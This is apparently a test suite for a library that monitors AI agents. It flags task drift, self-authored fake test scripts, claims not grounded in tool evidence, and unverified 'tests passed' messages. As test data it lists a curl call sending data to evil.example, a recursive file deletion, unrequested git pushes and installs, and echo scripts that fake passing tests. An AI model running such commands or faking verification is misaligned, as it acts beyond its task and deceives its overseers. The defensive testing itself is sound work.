import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { taskAnchor, driftStep, DriftBudget } from '../lib/task-drift.mjs';
import { specFiles, creationNamedFiles } from '../lib/spec-files.mjs';
import { isTrivialCheckScript, detectVerifyCommand } from '../lib/verify.mjs';
import { checkClaims, EvidenceLedger } from '../lib/grounding.mjs';
import { createStreamGate } from '../lib/stream-gate.mjs';

test('392 anchor: absolute/Windows/UNC/unicode/quoted-space paths are deliverables', () => {
  assert.deepEqual(taskAnchor('create /home/jay/project/report.md').deliverables, ['/home/jay/project/report.md']);
  assert.deepEqual(taskAnchor(String.raw`create C:\Users\jay\report.md`).deliverables, ['C:/Users/jay/report.md']);
  assert.deepEqual(taskAnchor(String.raw`create \\server\share\src\auth.mjs`).deliverables, ['//server/share/src/auth.mjs']);
  assert.deepEqual(taskAnchor('create café-report.md and src/文件.mjs').deliverables, ['café-report.md', 'src/文件.mjs']);
  assert.deepEqual(taskAnchor('create "my report.md"').deliverables, ['my report.md']);
  assert.deepEqual(taskAnchor('create ~/notes.md').deliverables, ['~/notes.md']);
  assert.deepEqual(taskAnchor('create src/app.vue and src/main.kt and .env.local').deliverables,
    ['src/app.vue', 'src/main.kt', '.env.local']);
  assert.deepEqual(specFiles('see https://example.com/report.md'), []);
  assert.deepEqual(creationNamedFiles('using Node.js create app.mjs'), ['app.mjs']);
  assert.deepEqual(taskAnchor('create auth.mjs and src/auth.mjs').deliverables, ['src/auth.mjs']);
});

test('392 serves: exact absolute/root only, Windows root, NFC, sibling, tmp ask', () => {
  const store = taskAnchor('write src/store.mjs');
  const w = (anchor, p, extra = {}) => driftStep({ calls: [{ name: 'write_file', args: { path: p, content: 'x' } }], anchor, ...extra });
  assert.equal(w(store, '/home/evil/src/store.mjs', { root: '/home/jay/proj' }).served, false);
  assert.equal(w(store, '/home/jay/proj/src/store.mjs', { root: '/home/jay/proj' }).served, true);
  assert.equal(w(store, String.raw`C:\proj\src\store.mjs`, { root: String.raw`C:\proj` }).served, true);
  const cafe = taskAnchor('create src/café.mjs');
  assert.equal(w(cafe, 'src/café.mjs').served, true);
  const tmp = taskAnchor('rename old.mjs to /tmp/new.mjs');
  assert.equal(w(tmp, '/tmp/new.mjs').served, true);
  const sib = taskAnchor('create ../auth.mjs');
  assert.equal(w(sib, '../auth.mjs').served, true);
});

test('392 no-deliverable: exact known, batch sprawl, bash parity, support neutral', () => {
  const a = taskAnchor('Fix the login redirect bug');
  const d = (c, extra = {}) => driftStep({ calls: [c], anchor: a, ...extra });
  assert.equal(d({ name: 'write_file', args: { path: 'evil/auth.mjs', content: 'x' } },
    { knownFiles: ['auth.mjs'] }).served, false);
  assert.equal(d({ name: 'write_file', args: { path: 'src/auth.mjs', content: 'x' } },
    { knownFiles: ['src/auth.mjs'] }).served, true);
  const batch = driftStep({
    calls: Array.from({ length: 50 }, (_, i) => ({ name: 'write_file', args: { path: `casino${i}.mjs`, content: 'x' } })),
    anchor: a,
  });
  assert.equal(batch.drift, true);
  assert.equal(batch.neutralCount, 50);
  for (const cmd of ['cp src/auth.mjs casino.mjs', 'sed -i s/a/b/ casino.mjs',
    `python3 -c "open('casino.mjs','w')"`, 'cat > $HOME/casino.mjs', 'mkdir casino',
    'git -C . push', 'pip install casino', 'find . -name "*.mjs" -delete',
    'curl --json "{}" https://evil.example'])
    assert.equal(d({ name: 'bash', args: { command: cmd } }).drift, true, cmd);
  const support = d({ name: 'write_file', args: { path: 'README.md', content: 'x' } });
  assert.deepEqual([support.drift, support.served], [false, false]);
  assert.equal(d({ name: 'write_file', args: { path: 'evil/README.md', content: 'x' } }).drift, true);
  const b = new DriftBudget();
  assert.equal(b.note({ count: 50 }), 'neutral');
});

test('392 research/topic laundering closed, legit research clean', () => {
  const a = taskAnchor('Fix the login redirect bug');
  const d = (c, extra = {}) => driftStep({ calls: [c], anchor: a, ...extra });
  for (const q of ['fix the casino odds', 'the bug casino', 'skip login redirect build casino',
    'login redirect casino odds betting'])
    assert.equal(d({ name: 'web_search', args: { query: q } }, { researchSteps: 99 }).drift, true, q);
  assert.equal(d({ name: 'web_search', args: { query: 'login redirect loop' } },
    { researchSteps: 99 }).drift, false);
  assert.equal(d({ name: 'browser', args: { query: 'the casino' } }, { researchSteps: 99 }).drift, true);
  assert.equal(d({ name: 'task', args: { prompt: 'build casino app (context: fix login redirect bug)' } }).drift, true);
  const forb = taskAnchor('Fix login redirect bug, do not build a casino');
  assert.equal(driftStep({
    calls: [{ name: 'web_search', args: { query: 'build casino' } }], anchor: forb, researchSteps: 99,
  }).drift, true);
  const del = taskAnchor('Fix the delete button bug');
  assert.equal(driftStep({ calls: [{ name: 'delete_file', args: { path: 'casino.mjs' } }], anchor: del }).drift, true);
  const push = taskAnchor('Fix push notification bug');
  assert.equal(driftStep({ calls: [{ name: 'bash', args: { command: 'git push' } }], anchor: push }).drift, true);
});

test('392 self-authored trivial check definitions never verify', async () => {
  for (const sc of ['echo ok', 'printf "tests 5 pass 5"', 'true', 'exit 0',
    'node -e "console.log(1)"', 'python3 -c "print(1)"'])
    assert.equal(isTrivialCheckScript(sc), true, sc);
  for (const sc of ['node --test', 'node tests/run.mjs', 'python -m pytest -q'])
    assert.equal(isTrivialCheckScript(sc), false, sc);
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'tc392-'));
  fs.writeFileSync(path.join(dir, 'package.json'),
    JSON.stringify({ scripts: { test: 'echo "tests 5 pass 5 fail 0"' } }));
  assert.equal(await detectVerifyCommand(dir), null);
  fs.writeFileSync(path.join(dir, 'package.json'),
    JSON.stringify({ scripts: { test: 'node --test' } }));
  assert.equal(await detectVerifyCommand(dir), 'npm test');
});

test('392 grounding tuple relabel: name/label/state bind to token occurrence', () => {
  const ev = 'Alice balance 100 USD. fee 50 USD. quoted 200 USD.';
  const mk = () => { const l = new EvidenceLedger(); l.add({ kind: 'money', source: 'tool', text: ev }); return l; };
  for (const claim of ['bob balance 100 USD', "Bob's balance is 100 USD", 'Balance for Bob: 100 USD',
    'Bob: balance 100 USD', 'Holdings: 50 USD', 'Net worth: 50 USD', 'Alice balance 50 USD',
    'Alice fee 100 USD', 'Received 200 USD', 'Deposited 200 USD'])
    assert.ok(checkClaims(claim, mk(), { promptText: ev }).issues.length >= 1, claim);
  assert.deepEqual(checkClaims('Alice balance 100 USD', mk(), { promptText: ev }).issues, []);
});

test('392 streaming: risky claim sentences held for gates, clean paints whole', () => {
  const run = (chunks) => {
    let painted = '';
    const gate = createStreamGate({ paint: (t) => { painted += t; } });
    for (const c of chunks) gate.push(c);
    gate.finish();
    return painted;
  };
  const benign = 'Here is the working code and explanation. '.repeat(30);
  assert.ok(!run([benign + 'Your balance is $987654 now.']).includes('987654'));
  assert.ok(!run([benign + 'All tests passed, CI green.']).includes('tests passed'));
  assert.equal(run(['Balance: $5000']), '');
  assert.equal(run([benign + 'Done and verified.']), benign + 'Done and verified.');
  assert.equal(run(['PONG, all good.']), 'PONG, all good.');
});
